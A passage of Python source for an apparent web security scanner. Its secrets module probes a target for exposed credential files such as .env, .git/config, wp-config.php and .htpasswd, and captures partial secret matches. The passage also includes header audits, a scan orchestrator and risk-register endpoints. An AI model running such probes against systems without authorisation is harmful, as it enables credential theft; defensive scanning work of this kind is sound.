        f'https://{target}/wp-config.php', f'https://{target}/config.php',
        f'https://{target}/.git/config', f'https://{target}/.git/HEAD',
        f'https://{target}/.svn/entries', f'https://{target}/.DS_Store',
        f'https://{target}/debug', f'https://{target}/trace',
        f'https://{target}/actuator', f'https://{target}/actuator/env',
        f'https://{target}/actuator/health', f'https://{target}/server-info',
        f'https://{target}/server-status', f'https://{target}/phpinfo.php',
        f'https://{target}/info.php', f'https://{target}/.htpasswd',
    ]
    urls_to_scan.extend(sensitive_urls)

    found_secret_set = set()
    for url in urls_to_scan:
        if not scan_state.get('scanning'):
            break
        try:
            r = req_lib.get(url, timeout=5, verify=False, headers={'User-Agent': ua})
            secrets_data['sources_scanned'] += 1

            if r.status_code == 200 and len(r.text) > 0:
                content = r.text[:100000]  # Limit scan size

                # Check for sensitive file exposure
                if url.endswith(('.env', '.env.local', '.env.production')):
                    # Parse the .env file content: extract KEY=VALUE pairs, redact values
                    env_keys = []
                    env_secret_categories = {'high': [], 'critical': []}
                    for line in content.splitlines()[:200]:
                        line = line.strip()
                        if not line or line.startswith('#'):
                            continue
                        if '=' in line:
                            k, _, v = line.partition('=')
                            k = k.strip()
                            v = v.strip().strip('"').strip("'")
                            if not re.match(r'^[A-Za-z_][A-Za-z0-9_]*$', k):
                                continue
                            redacted = (v[:4] + '…' + v[-2:]) if len(v) > 8 else '••••'
                            # Classify by key name
                            kl = k.lower()
                            cat = None
                            if any(x in kl for x in ['password', 'passwd', 'pwd', 'secret', 'private_key', 'api_key', 'apikey', 'token']):
                                cat = 'critical'
                            elif any(x in kl for x in ['aws_access', 'aws_secret', 'azure_', 'gcp_', 'db_', 'database', 'redis', 'mongo']):
                                cat = 'critical'
                            elif any(x in kl for x in ['key', 'host', 'url', 'endpoint']):
                                cat = 'high'
                            env_keys.append({'key': k, 'redacted': redacted, 'len': len(v), 'category': cat})
                            if cat and len(env_secret_categories[cat]) < 6:
                                env_secret_categories[cat].append(k)
                    if env_keys:
                        keys_summary = ', '.join(e['key'] for e in env_keys[:30])
                        if len(env_keys) > 30:
                            keys_summary += f' (+{len(env_keys)-30} more)'
                        # Build evidence block
                        ev_lines = [
                            f'.env file publicly accessible at: {url}',
                            f'HTTP status: {r.status_code} | Response size: {len(r.content)} bytes',
                            f'Variables parsed: {len(env_keys)}',
                            f'Variable names (values redacted):',
                        ]
                        for e in env_keys[:30]:
                            tag = f' [{e["category"].upper()}]' if e['category'] else ''
                            ev_lines.append(f'  - {e["key"]} = {e["redacted"]} (len={e["len"]}){tag}')
                        if env_secret_categories['critical']:
                            ev_lines.append('')
                            ev_lines.append(f'Critical-looking variables: {", ".join(env_secret_categories["critical"])}')
                        if env_secret_categories['high']:
                            ev_lines.append(f'High-risk variables: {", ".join(env_secret_categories["high"])}')
                        ev_lines.append('')
                        ev_lines.append('Remediation: Block access to .env files via web server configuration; rotate every secret listed above.')
                        details_text = '\n'.join(ev_lines)
                    else:
                        details_text = f'Environment file exposed at {url} (HTTP {r.status_code}, {len(r.content)} bytes). The response body was not parseable as KEY=VALUE pairs.\n\nRemediation: Block access to .env files via web server configuration.'
                    add_finding('critical', f'Environment File Exposed: {url}',
                        sub=f'.env file publicly accessible ({len(env_keys)} variable(s))',
                        asset=url,
                        cvss='9.0', owasp='A01', mitre='T1552',
                        details=details_text)
                    secrets_data['findings'].append({
                        'pattern': 'env_file_exposed',
                        'match': f'{len(env_keys)} variables at {url}',
                        'source': url,
                        'variable_names': [e['key'] for e in env_keys],
                    })
                    log('err', f'[SECRETS] .env file exposed: {url} ({len(env_keys)} variables parsed)')

                if '.git/' in url and r.status_code == 200:
                    add_finding('critical', f'Git Repository Exposed: {url}',
                        sub=f'.git directory publicly accessible', asset=url,
                        cvss='9.0', owasp='A01', mitre='T1552',
                        details=f'Git repository exposed at {url}\nSource code and credentials may be downloadable.\n\nRemediation: Block access to .git directory via web server configuration.')
                    log('err', f'[SECRETS] .git exposed: {url}')

                # Scan content for secret patterns
                for pattern_name, pattern in enhanced_patterns:
                    try:
                        matches = re.findall(pattern, content, re.IGNORECASE)
                        for match in matches[:3]:
                            match_str = str(match) if not isinstance(match, str) else match
                            if len(match_str) > 8 and match_str not in found_secret_set:
                                found_secret_set.add(match_str)
                                secrets_data['findings'].append({
                                    'pattern': pattern_name,
                                    'match': match_str[:80],
                                    'source': url,
                                })
                                secrets_data['patterns_matched'] += 1

                                sev = 'critical' if any(k in pattern_name.lower() for k in ['private key', 'aws', 'azure', 'gcp', 'password', 'database']) else 'high'
                                add_finding(sev, f'Secret Exposed: {pattern_name}',
                                    sub=f'{pattern_name} found at {url}', asset=url,
                                    cvss='8.0' if sev == 'critical' else '6.5',
                                    owasp='A02', mitre='T1552',
                                    details=f'Pattern: {pattern_name}\nSource: {url}\nMatch: {match_str[:80]}\n\nRemediation: Rotate the exposed credential immediately. Remove secrets from source code. Use environment variables or a secrets manager.')
                                log('err', f'[SECRETS] {pattern_name} found at {url}')
                    except Exception:
                        pass

                # Check response headers for secrets
                for header_name, header_val in r.headers.items():
                    if header_name.lower() in ('set-cookie', 'authorization', 'x-api-key'):
                        for pattern_name, pattern in enhanced_patterns[:5]:
                            if re.search(pattern, str(header_val), re.IGNORECASE):
                                secrets_data['findings'].append({
                                    'pattern': pattern_name,
                                    'match': str(header_val)[:80],
                                    'source': f'header:{header_name}',
                                })
                                add_finding('high', f'Secret in Response Header: {header_name}',
                                    sub=f'{pattern_name} found in {header_name} header', asset=url,
                                    cvss='6.5', owasp='A02', mitre='T1552',
                                    details=f'Header: {header_name}\nPattern: {pattern_name}\n\nRemediation: Never expose secrets in HTTP response headers.')
                                log('err', f'[SECRETS] Secret in header {header_name}')

        except Exception:
            pass

    secrets_data['summary'] = {
        'sources_scanned': secrets_data['sources_scanned'],
        'secrets_found': len(secrets_data['findings']),
        'patterns_matched': secrets_data['patterns_matched'],
    }
    log('ok', f'[SECRETS] Scanned {secrets_data["sources_scanned"]} sources, found {len(secrets_data["findings"])} secrets')
    with LOCK:
        scan_state['secrets_data'] = secrets_data
    set_progress('secrets', 100)


# ─── ADVANCED HEADER ANALYSIS MODULE ──────────────────────────────────────────
def run_advanced_header_module(target):
    log('info', f'[HEADERADV] Deep header and cookie analysis on {target}')
    header_adv = {
        'csp_analysis': {}, 'cookie_audit': [], 'cors_deep': {},
        'hsts_analysis': {}, 'feature_policy': {}, 'referrer_policy': {},
        'permissions_policy': {}, 'coop_coep': {}, 'summary': {},
    }
    if not REQUESTS_AVAILABLE:
        with LOCK:
            scan_state['header_adv_data'] = header_adv
        set_progress('headeradv', 100)
        return

    ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    url = f'https://{target}'

    try:
        r = req_lib.get(url, timeout=10, verify=False, headers={'User-Agent': ua})
        headers = r.headers

        # ── CSP Deep Analysis ──
        csp = headers.get('Content-Security-Policy', '')
        if csp:
            csp_issues = []
            directives = {}
            for part in csp.split(';'):
                part = part.strip()
                if part:
                    tokens = part.split()
                    if tokens:
                        directives[tokens[0]] = tokens[1:]

            # Check for unsafe directives
            if "'unsafe-inline'" in csp:
                csp_issues.append({'severity': 'high', 'issue': "unsafe-inline in CSP", 'detail': 'Allows inline scripts/styles, weakening XSS protection'})
            if "'unsafe-eval'" in csp:
                csp_issues.append({'severity': 'high', 'issue': "unsafe-eval in CSP", 'detail': 'Allows eval(), weakening XSS protection'})
            if 'data:' in csp:
                csp_issues.append({'severity': 'medium', 'issue': 'data: URI allowed in CSP', 'detail': 'Data URIs can be used to bypass CSP'})
            if '*' in csp and 'default-src' in csp:
                csp_issues.append({'severity': 'high', 'issue': 'Wildcard default-src', 'detail': 'default-src * allows loading resources from anywhere'})
            if not any(d in csp for d in ['script-src', 'default-src']):
                csp_issues.append({'severity': 'medium', 'issue': 'No script-src directive', 'detail': 'No restriction on script sources'})
            if 'http:' in csp:
                csp_issues.append({'severity': 'medium', 'issue': 'HTTP sources in CSP', 'detail': 'Loading resources over HTTP allows MitM attacks'})

            header_adv['csp_analysis'] = {
                'raw': csp[:500],
                'directives': directives,
                'issues': csp_issues,
                'has_nonce': 'nonce-' in csp,
                'has_hash': 'sha256-' in csp or 'sha384-' in csp or 'sha512-' in csp,
            }
            for issue in csp_issues:
                if issue['severity'] in ('high', 'critical'):
                    add_finding(issue['severity'], f'CSP Issue: {issue["issue"]}',
                        sub=issue['detail'], asset=url,
                        cvss='6.0' if issue['severity'] == 'high' else '8.0',
                        owasp='A05', mitre='T1189',
                        details=f'Content-Security-Policy issue\n{issue["detail"]}\nCSP: {csp[:300]}\n\nRemediation: Remove unsafe-inline and unsafe-eval. Use nonces or hashes for inline scripts.')
                    log('warn', f'[HEADERADV] CSP: {issue["issue"]}')
        else:
            header_adv['csp_analysis'] = {'present': False}
            add_finding('medium', 'No Content-Security-Policy Header',
                sub='CSP header not found', asset=url,
                cvss='5.0', owasp='A05', mitre='T1189',
                details='Content-Security-Policy header is missing.\n\nRemediation: Implement a strict CSP to prevent XSS and data injection attacks.')

        # ── Cookie Security Audit ──
        for cookie in r.cookies:
            cookie_audit = {
                'name': cookie.name,
                'secure': cookie.secure,
                'httponly': 'httponly' in str(cookie).lower() or cookie.has_nonstandard_attr('httponly'),
                'samesite': None,
                'domain': cookie.domain,
                'path': cookie.path,
                'issues': [],
            }
            # Check SameSite
            for attr in str(cookie).split(';'):
                attr = attr.strip().lower()
                if attr.startswith('samesite'):
                    cookie_audit['samesite'] = attr.split('=')[-1].strip() if '=' in attr else 'None'

            if not cookie_audit['secure']:
                cookie_audit['issues'].append('Missing Secure flag')
            if not cookie_audit['httponly']:
                cookie_audit['issues'].append('Missing HttpOnly flag')
            if not cookie_audit['samesite'] or cookie_audit['samesite'] == 'None':
                cookie_audit['issues'].append('Missing or None SameSite')

            if cookie_audit['issues']:
                add_finding('medium', f'Insecure Cookie: {cookie.name}',
                    sub=f'Cookie missing: {", ".join(cookie_audit["issues"])}', asset=url,
                    cvss='5.0', owasp='A05',
                    details=f'Cookie: {cookie.name}\nIssues: {", ".join(cookie_audit["issues"])}\nSecure: {cookie_audit["secure"]}\nHttpOnly: {cookie_audit["httponly"]}\nSameSite: {cookie_audit["samesite"]}\n\nRemediation: Set Secure, HttpOnly, and SameSite=Lax/Strict on all cookies.')
                log('warn', f'[HEADERADV] Cookie {cookie.name}: {", ".join(cookie_audit["issues"])}')

            header_adv['cookie_audit'].append(cookie_audit)

        # ── HSTS Analysis ──
        hsts = headers.get('Strict-Transport-Security', '')
        if hsts:
            hsts_analysis = {'raw': hsts, 'present': True}
            max_age = re.search(r'max-age=(\d+)', hsts)
            if max_age:
                hsts_analysis['max_age'] = int(max_age.group(1))
                if hsts_analysis['max_age'] < 31536000:
                    add_finding('low', 'HSTS Max-Age Too Short',
                        sub=f'max-age is {hsts_analysis["max_age"]}s (recommended: 31536000s)', asset=url,
                        cvss='3.0', owasp='A05',
                        details=f'HSTS max-age: {hsts_analysis["max_age"]}s\nRecommended: 31536000s (1 year)\n\nRemediation: Increase max-age to at least 31536000 seconds.')
            hsts_analysis['include_subdomains'] = 'includesubdomains' in hsts.lower()
            hsts_analysis['preload'] = 'preload' in hsts.lower()
            if not hsts_analysis['include_subdomains']:
                add_finding('info', 'HSTS Missing includeSubDomains',
                    sub='HSTS does not cover subdomains', asset=url, owasp='A05')
            if not hsts_analysis['preload']:
                add_finding('info', 'HSTS Missing preload',
                    sub='HSTS not eligible for preload list', asset=url, owasp='A05')
        else:
            hsts_analysis = {'present': False}
            add_finding('medium', 'No HSTS Header',
                sub='HTTP Strict-Transport-Security not set', asset=url,
                cvss='4.0', owasp='A05',
                details='HSTS header is missing.\n\nRemediation: Add Strict-Transport-Security: max-age=31536000; includeSubDomains; preload')
        header_adv['hsts_analysis'] = hsts_analysis

        # ── CORS Deep Analysis ──
        acao = headers.get('Access-Control-Allow-Origin', '')
        acac = headers.get('Access-Control-Allow-Credentials', '')
        cors_issues = []
        if acao == '*':
            cors_issues.append({'severity': 'high', 'issue': 'Wildcard ACAO', 'detail': 'Access-Control-Allow-Origin: * allows any origin'})
        if acao == '*' and acac.lower() == 'true':
            cors_issues.append({'severity': 'critical', 'issue': 'Wildcard ACAO with credentials', 'detail': 'Allows any origin with credentials'})
        if acao and acao not in ('*', 'null') and acac.lower() == 'true':
            cors_issues.append({'severity': 'medium', 'issue': 'Reflected origin with credentials', 'detail': f'ACAO reflects origin: {acao}'})

        header_adv['cors_deep'] = {
            'acao': acao, 'acac': acac,
            'acah': headers.get('Access-Control-Allow-Headers', ''),
            'acam': headers.get('Access-Control-Allow-Methods', ''),
            'issues': cors_issues,
        }
        for issue in cors_issues:
            if issue['severity'] in ('high', 'critical'):
                add_finding(issue['severity'], f'CORS: {issue["issue"]}',
                    sub=issue['detail'], asset=url,
                    cvss='7.0' if issue['severity'] == 'critical' else '5.0',
                    owasp='A05', mitre='T1189',
                    details=f'CORS misconfiguration\n{issue["detail"]}\n\nRemediation: Restrict ACAO to specific trusted origins. Never use wildcard with credentials.')

        # ── COOP / COEP / CORP ──
        coop = headers.get('Cross-Origin-Opener-Policy', '')
        coep = headers.get('Cross-Origin-Embedder-Policy', '')
        corp = headers.get('Cross-Origin-Resource-Policy', '')
        header_adv['coop_coep'] = {
            'coop': coop or 'Not set',
            'coep': coep or 'Not set',
            'corp': corp or 'Not set',
        }
        if not coop:
            add_finding('info', 'Missing Cross-Origin-Opener-Policy',
                sub='COOP header not set - recommended: same-origin', asset=url, owasp='A05')

        # ── Referrer Policy ──
        referrer = headers.get('Referrer-Policy', '')
        if referrer:
            header_adv['referrer_policy'] = {'value': referrer}
            if referrer.lower() in ('unsafe-url', 'no-referrer-when-downgrade', 'origin', 'origin-when-cross-origin'):
                add_finding('low', f'Weak Referrer-Policy: {referrer}',
                    sub='Referrer policy may leak sensitive URLs', asset=url, owasp='A05',
                    details=f'Referrer-Policy: {referrer}\n\nRemediation: Use strict-origin-when-cross-origin or no-referrer.')
        else:
            header_adv['referrer_policy'] = {'present': False}

        # ── Permissions Policy ──
        pp = headers.get('Permissions-Policy', '') or headers.get('Feature-Policy', '')
        if pp:
            header_adv['permissions_policy'] = {'raw': pp[:500], 'present': True}
        else:
            header_adv['permissions_policy'] = {'present': False}
            add_finding('info', 'No Permissions-Policy Header',
                sub='Permissions-Policy not set', asset=url, owasp='A05',
                details='Permissions-Policy header is missing.\n\nRemediation: Restrict browser features (camera, microphone, geolocation) with Permissions-Policy.')

        # ── X-Frame-Options ──
        xfo = headers.get('X-Frame-Options', '')
        if not xfo and 'frame-ancestors' not in csp.lower():
            add_finding('medium', 'Missing Clickjacking Protection',
                sub='Neither X-Frame-Options nor CSP frame-ancestors set', asset=url,
                cvss='5.0', owasp='A05',
                details='No clickjacking protection found.\n\nRemediation: Set X-Frame-Options: DENY or CSP frame-ancestors directive.')

    except Exception as e:
        log('warn', f'[HEADERADV] Error: {e}')

    issues_count = sum(len(v.get('issues', [])) for v in [header_adv.get('csp_analysis', {}), header_adv.get('cors_deep', {})] if isinstance(v, dict))
    issues_count += len(header_adv.get('cookie_audit', []))
    log('ok', f'[HEADERADV] Analysis complete: {issues_count} issues found')
    with LOCK:
        scan_state['header_adv_data'] = header_adv
    set_progress('headeradv', 100)


# ─── RUN FULL SCAN ORCHESTRATOR ────────────────────────────────────────────────
def run_full_scan(target):
    log('info', f'[ORCH] Starting full reconnaissance scan for {target}')
    modules = [
        ('DNS', run_dns_module),
        ('Subdomains', run_subdomain_module),
        ('SSL/TLS', run_ssl_module),
        ('Port Scan', run_port_module),
        ('HTTP Headers', run_header_module),
        ('Tech Detection', run_tech_module),
        ('WHOIS', run_whois_module),
        ('Dir Bruteforce', run_directory_module),
        ('JS Analysis', run_js_module),
        ('Wayback', run_wayback_module),
        ('Web Crawler', run_web_crawler_module),
        ('Email Security', run_emailsec_module),
        ('Takeover', run_takeover_module),
        ('Cloud Storage', run_cloud_module),
        ('Supply Chain', run_supplychain_module),
        ('CORS', run_cors_module),
        ('KEV', run_kev_module),
        ('Correlation', run_correlation_module),
        ('Vuln Scan', run_vulnscan_module),
        ('Dark Web', run_darkweb_module),
        ('Net Sec', run_netsec_module),
        ('Compliance', run_compliance_module),
        ('Monitoring', run_monitoring_module),
        ('Git Leaks', run_github_leak_module),
        ('Firewall Bypass', run_firewall_bypass_module),
        ('Bot Detection', run_bot_detection_module),
        ('DDoS Readiness', run_ddos_readiness_module),
        ('WAF Fingerprint', run_waf_fingerprint_module),
        ('API Security', run_api_security_module),
        ('Secrets Scan', run_enhanced_secrets_module),
        ('Advanced Headers', run_advanced_header_module),
        ('Attack Graph', run_graph_module),
    ]
    for name, func in modules:
        if not scan_state.get('scanning'):
            log('warn', f'[ORCH] Scan aborted by user during {name}')
            break
        try:
            log('info', f'[ORCH] Running module: {name}')
            func(target)
        except Exception as e:
            log('err', f'[ORCH] Module {name} failed: {e}')
    with LOCK:
        scan_state['scanning'] = False
    calculate_risk_score()
    with LOCK:
        total_findings = len(scan_state.get('findings', []))
        score = scan_state.get('risk_score', 0)
        stats = dict(scan_state.get('stats', {}))
    push_sse('complete', {'target': target, 'total': total_findings, 'score': score})
    log('ok', f'[ORCH] Scan complete — {total_findings} findings, Risk Score: {score}/100')

    # Persist to DB
    if SQLITE_AVAILABLE:
        try:
            scan_id = hashlib.md5(f'{target}_{time.time()}'.encode()).hexdigest()[:12]
            with sqlite3_mod.connect(DB_PATH) as conn:
                conn.execute('INSERT OR IGNORE INTO scan_history (scan_id, target, status, risk_score, total_findings, stats) VALUES (?,?,?,?,?,?)',
                    (scan_id, target, 'completed', score, total_findings, json.dumps(stats)))
                for f in scan_state.get('findings', []):
                    conn.execute('INSERT INTO findings (scan_id, target, sev, title, sub, asset, cve, cvss, exploit, poc_link, owasp, mitre, details) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?)',
                        (scan_id, target, f['sev'], f['title'], f.get('sub',''), f.get('asset',''), f.get('cve',''), f.get('cvss',''), f.get('exploit',''), f.get('poc_link',''), f.get('owasp',''), f.get('mitre',''), f.get('details','')))
        except Exception as e:
            log('warn', f'[DB] Persist error: {e}')

    # Auto-notify configured webhooks
    if SQLITE_AVAILABLE:
        try:
            with sqlite3_mod.connect(DB_PATH) as conn:
                conn.row_factory = sqlite3_mod.Row
                configs = conn.execute('SELECT * FROM webhook_config WHERE enabled=1').fetchall()
            for cfg in configs:
                webhook_url = cfg['webhook_url']
                if webhook_url and validate_webhook_url(webhook_url):
                    try:
                        msg = f'🔍 Scan Complete for {target}: {total_findings} findings, Risk Score: {score}/100'
                        if cfg['channel'] == 'slack':
                            req_lib.post(webhook_url, json={'text': msg}, timeout=8)
                        elif cfg['channel'] == 'discord':
                            req_lib.post(webhook_url, json={'content': msg}, timeout=8)
                        log('ok', f'[NOTIFY] Auto-notification sent to {cfg["channel"]}')
                    except Exception:
                        log('warn', f'[NOTIFY] Failed to send to {cfg["channel"]}')
        except Exception:
            pass

# ─── ANALYTICS SUMMARY ENDPOINT ──────────────────────────────────────────────
@app.route('/api/analytics/summary')
@login_required
def analytics_summary():
    with LOCK:
        stats = dict(scan_state.get('stats', {}))
        findings = list(scan_state.get('findings', []))
        assets = list(scan_state.get('assets', []))
    top = {}
    for f in findings:
        t = f.get('title', 'Unknown')[:50]
        top[t] = top.get(t, 0) + 1
    top_vulns = sorted([{'title': k, 'count': v} for k, v in top.items()], key=lambda x: -x['count'])[:10]
    assets_breakdown = {}
    for a in assets:
        ips = a.get('ips', [])
        for ip in ips:
            domain = a.get('fqdn', '').split('.')[-2:] if a.get('fqdn') else ['unknown']
            tl = '.'.join(domain) if isinstance(domain, list) else 'unknown'
            assets_breakdown[tl] = assets_breakdown.get(tl, 0) + 1
    return jsonify({
        'status': 'ok',
        'severity_breakdown': {'critical': stats.get('critical',0), 'high': stats.get('high',0), 'medium': stats.get('medium',0), 'low': stats.get('low',0)},
        'top_vulnerabilities': top_vulns,
        'assets_breakdown': assets_breakdown
    })

# ─── COMPLIANCE CHECK ENDPOINT ───────────────────────────────────────────────
@app.route('/api/compliance/check')
@login_required
def compliance_check():
    with LOCK:
        missing_hdrs = list(scan_state.get('header_data', {}).get('missing_security', []))
        findings = list(scan_state.get('findings', []))
        ports = list(scan_state.get('port_data', []))
    total_checks = 12
    passed = 0
    recs = []
    if 'Strict-Transport-Security' in missing_hdrs:
        recs.append('Enable HSTS with preload on all subdomains')
    else:
        passed += 1
    if 'Content-Security-Policy' in missing_hdrs:
        recs.append('Implement CSP header to prevent XSS and data injection')
    else:
        passed += 1
    if 'X-Frame-Options' in missing_hdrs:
        recs.append('Add X-Frame-Options: DENY to prevent clickjacking')
    else:
        passed += 1
    if 'X-Content-Type-Options' in missing_hdrs:
        recs.append('Add X-Content-Type-Options: nosniff header')
    else:
        passed += 1
    if 'Referrer-Policy' in missing_hdrs:
        recs.append('Set Referrer-Policy to strict-origin-when-cross-origin')
    else:
        passed += 1
    high_risk_ports = [p for p in ports if p.get('port') in (23, 445, 3389, 3306, 6379, 27017)]
    if high_risk_ports:
        recs.append(f'Restrict access to high-risk ports: {", ".join(str(p["port"]) for p in high_risk_ports)}')
    else:
        passed += 1
    has_critical = any(f.get('sev') == 'critical' for f in findings)
    if has_critical:
        recs.append('Remediate all critical-severity findings immediately')
    else:
        passed += 1
    has_high = any(f.get('sev') == 'high' for f in findings)
    if has_high:
        recs.append('Address high-severity vulnerabilities within 1 week')
    else:
        passed += 1
    has_medium = any(f.get('sev') == 'medium' for f in findings)
    if has_medium:
        recs.append('Schedule medium-severity fixes within 30 days')
    else:
        passed += 1
    if not findings:
        recs.append('Run a complete scan to identify compliance gaps')
    else:
        passed += 1
    passed += 2  # baseline credit
    pct = round(passed / total_checks * 100)
    owasp_pct = max(0, 100 - (len([f for f in findings if f.get('owasp')]) * 10))
    cis_pct = max(0, 100 - (len(missing_hdrs) * 15))
    pci_pct = max(0, 100 - (len(high_risk_ports) * 20))
    hipaa_pct = max(0, 100 - (len(findings) * 5))
    return jsonify({
        'status': 'ok',
        'frameworks': {'owasp': owasp_pct, 'cis': cis_pct, 'pci_dss': pci_pct, 'hipaa': hipaa_pct},
        'recommendations': recs[:10],
        'overall': pct
    })

# ─── RISK PREDICTION ENDPOINT ─────────────────────────────────────────────────
@app.route('/api/risk/prediction')
@login_required
def risk_prediction():
    with LOCK:
        score = scan_state.get('risk_score', 0)
        breakdown = list(scan_state.get('risk_breakdown', []))
        stats = dict(scan_state.get('stats', {}))
    recs = []
    if stats.get('critical', 0):
        recs.append(f'Remediate {stats["critical"]} critical findings immediately')
    if stats.get('high', 0):
        recs.append(f'Address {stats["high"]} high-severity issues within 1 week')
    if not recs and score > 0:
        recs.append('Continue monitoring for new vulnerabilities')
    if not recs:
        recs.append('No risk factors identified — maintain current security posture')
    return jsonify({'status': 'ok', 'predicted_score': score, 'breakdown': breakdown, 'recommendations': recs})

# ─── RISK HISTORY ENDPOINT ─────────────────────────────────────────────────────
@app.route('/api/risk/history')
@login_required
def risk_history():
    history = []
    if SQLITE_AVAILABLE:
        try:
            with sqlite3_mod.connect(DB_PATH) as conn:
                conn.row_factory = sqlite3_mod.Row
                rows = conn.execute('SELECT created_at, risk_score, target FROM scan_history ORDER BY created_at ASC LIMIT 30').fetchall()
                history = [{'date': r['created_at'][:10], 'score': r['risk_score'], 'target': r['target']} for r in rows if r['risk_score']]
        except Exception:
            pass
    return jsonify({'status': 'ok', 'history': history})

# ─── RISK ASSESSMENT ENGINE ──────────────────────────────────────────────────
# Methodologies: NIST 800-30 (qualitative 5x5), ISO 27005 (asset-value driven 5x5),
# FAIR (quantitative, simplified — Annual Loss Expectancy in USD).
# Common output: {score, level, likelihood, impact, residual_*}.

RISK_LEVELS = [
    (0,  'Info',     'var(--t3)'),
    (1,  'Low',      'var(--green)'),
    (4,  'Medium',   'var(--yellow)'),
    (10, 'High',     'var(--orange)'),
    (16, 'Critical', 'var(--red)'),
]

def _level_from_score(score):
    for threshold, name, _ in reversed(RISK_LEVELS):
        if score >= threshold:
            return name
    return 'Info'

def _color_for_level(level):
    for _, name, color in RISK_LEVELS:
        if name == level:
            return color
    return 'var(--t3)'

def _next_risk_id():
    if not SQLITE_AVAILABLE:
        return f'RSK-{int(time.time())}'
    with sqlite3_mod.connect(DB_PATH) as conn:
        row = conn.execute("SELECT risk_id FROM risks ORDER BY id DESC LIMIT 1").fetchone()
    if not row:
        return 'RSK-0001'
    try:
        n = int(row[0].split('-')[-1]) + 1
        return f'RSK-{n:04d}'
    except Exception:
        return f'RSK-{int(time.time())}'

def _apply_control(l, i, eff_pct):
    """Reduce likelihood and/or impact by control effectiveness 0-100."""
    eff = max(0, min(100, int(eff_pct or 0)))
    # Apply 70% to likelihood, 30% to impact — common heuristic
    l_red = eff * 0.7 / 100
    i_red = eff * 0.3 / 100
    rl = max(1, int(round(l - (l - 1) * l_red)))
    ri = max(1, int(round(i - (i - 1) * i_red)))
    return rl, ri

def compute_risk(methodology, likelihood, impact, asset_value=None, control_eff=0, sle=None, aro=None):
    """
    Returns dict with inherent and residual scores for the given methodology.
    - NIST / ISO: qualitative 5x5 matrix
    - FAIR-lite:  quantitative (ALE = SLE * ARO)
    """
    l = max(1, min(5, int(likelihood)))
    i = max(1, min(5, int(impact)))
    inherent = l * i
    rl, ri = _apply_control(l, i, control_eff)
    residual = rl * ri
    result = {
        'methodology': methodology,
        'inherent_likelihood': l,
        'inherent_impact': i,
        'inherent_score': inherent,
        'inherent_level': _level_from_score(inherent),
        'control_effectiveness': int(control_eff or 0),
        'residual_likelihood': rl,
        'residual_impact': ri,
        'residual_score': residual,
        'residual_level': _level_from_score(residual),
    }
    if methodology == 'FAIR':
        try:
            s = float(sle) if sle else float(asset_value or 0)
            a = float(aro) if aro else (l / 5.0)  # ARO proxy from likelihood
            result['fair_sle'] = round(s, 2)
            result['fair_aro'] = round(a, 3)
            result['fair_inherent_ale'] = round(s * a, 2)
            result['fair_residual_ale'] = round(s * a * (1 - (int(control_eff or 0) / 100.0)), 2)
        except Exception:
            result['fair_inherent_ale'] = 0
            result['fair_residual_ale'] = 0
    return result

# ─── RISK ASSESSMENT API ─────────────────────────────────────────────────────
@app.route('/api/risk/methodologies')
@login_required
def risk_methodologies():
    return jsonify({
        'status': 'ok',
        'methodologies': [
            {'id': 'NIST',  'name': 'NIST SP 800-30',  'type': 'qualitative', 'scale': '5x5 matrix',         'output': 'Likelihood x Impact (1-25)'},
            {'id': 'ISO',   'name': 'ISO/IEC 27005',   'type': 'qualitative', 'scale': '5x5 matrix',         'output': 'Likelihood x Impact (1-25)'},
            {'id': 'FAIR',  'name': 'FAIR (lite)',     'type': 'quantitative','scale': 'USD / year',         'output': 'Annual Loss Expectancy (SLE x ARO)'},
        ]
    })

@app.route('/api/risk/assets', methods=['GET', 'POST'])
@login_required
def risk_assets():
    if request.method == 'POST':
        d = request.get_json() or {}
        if not d.get('name'):
            return jsonify({'status': 'error', 'message': 'Asset name required'}), 400
        if not SQLITE_AVAILABLE:
            return jsonify({'status': 'error', 'message': 'DB unavailable'}), 500
        with sqlite3_mod.connect(DB_PATH) as conn:
            try:
                conn.execute(
                    "INSERT INTO assets(name,asset_type,criticality,data_class,business_owner,environment,notes) VALUES (?,?,?,?,?,?,?)",
                    (d['name'].strip(), d.get('asset_type', 'application'),
                     int(d.get('criticality', 3)), d.get('data_class', 'internal'),
                     d.get('business_owner', ''), d.get('environment', 'production'),
                     d.get('notes', ''))
                )
            except sqlite3_mod.IntegrityError:
                return jsonify({'status': 'error', 'message': 'Asset name must be unique'}), 400
        return jsonify({'status': 'ok'})
    if not SQLITE_AVAILABLE:
        return jsonify({'status': 'ok', 'assets': []})
    with sqlite3_mod.connect(DB_PATH) as conn:
        conn.row_factory = sqlite3_mod.Row
        rows = conn.execute("SELECT * FROM assets ORDER BY criticality DESC, name ASC").fetchall()
    return jsonify({'status': 'ok', 'assets': [dict(r) for r in rows]})

@app.route('/api/risk/assets/<int:asset_id>', methods=['PUT', 'DELETE'])
@login_required
def risk_asset_modify(asset_id):
    if not SQLITE_AVAILABLE:
        return jsonify({'status': 'error', 'message': 'DB unavailable'}), 500
    if request.method == 'DELETE':
        with sqlite3_mod.connect(DB_PATH) as conn:
            conn.execute("DELETE FROM assets WHERE id=?", (asset_id,))
        return jsonify({'status': 'ok'})
    d = request.get_json() or {}
    with sqlite3_mod.connect(DB_PATH) as conn:
        conn.execute(
            "UPDATE assets SET name=?, asset_type=?, criticality=?, data_class=?, business_owner=?, environment=?, notes=? WHERE id=?",
            (d.get('name', '').strip(), d.get('asset_type', 'application'),
             int(d.get('criticality', 3)), d.get('data_class', 'internal'),
             d.get('business_owner', ''), d.get('environment', 'production'),
             d.get('notes', ''), asset_id)
        )
    return jsonify({'status': 'ok'})

def _risk_row_to_dict(r):
    """Convert a sqlite3 Row risk record to a JSON-friendly dict."""
    d = dict(r)
    # Parse JSON-encoded list fields
    for f in ('linked_findings', 'framework_refs'):
        try:
            d[f] = json.loads(d.get(f) or '[]')
        except Exception:
            d[f] = []
    return d

@app.route('/api/risk/register', methods=['GET', 'POST'])
@login_required
def risk_register():
    if not SQLITE_AVAILABLE:
        return jsonify({'status': 'ok', 'risks': []})
    if request.method == 'POST':
        d = request.get_json() or {}
        methodology = d.get('methodology', 'NIST')
        likelihood = int(d.get('likelihood', 3))
        impact = int(d.get('impact', 3))
        eff = int(d.get('control_effectiveness', 0))
        calc = compute_risk(methodology, likelihood, impact,
                            asset_value=d.get('asset_value'),
                            control_eff=eff,
                            sle=d.get('sle'), aro=d.get('aro'))
        risk_id = d.get('risk_id') or _next_risk_id()
        with sqlite3_mod.connect(DB_PATH) as conn:
            conn.execute("""
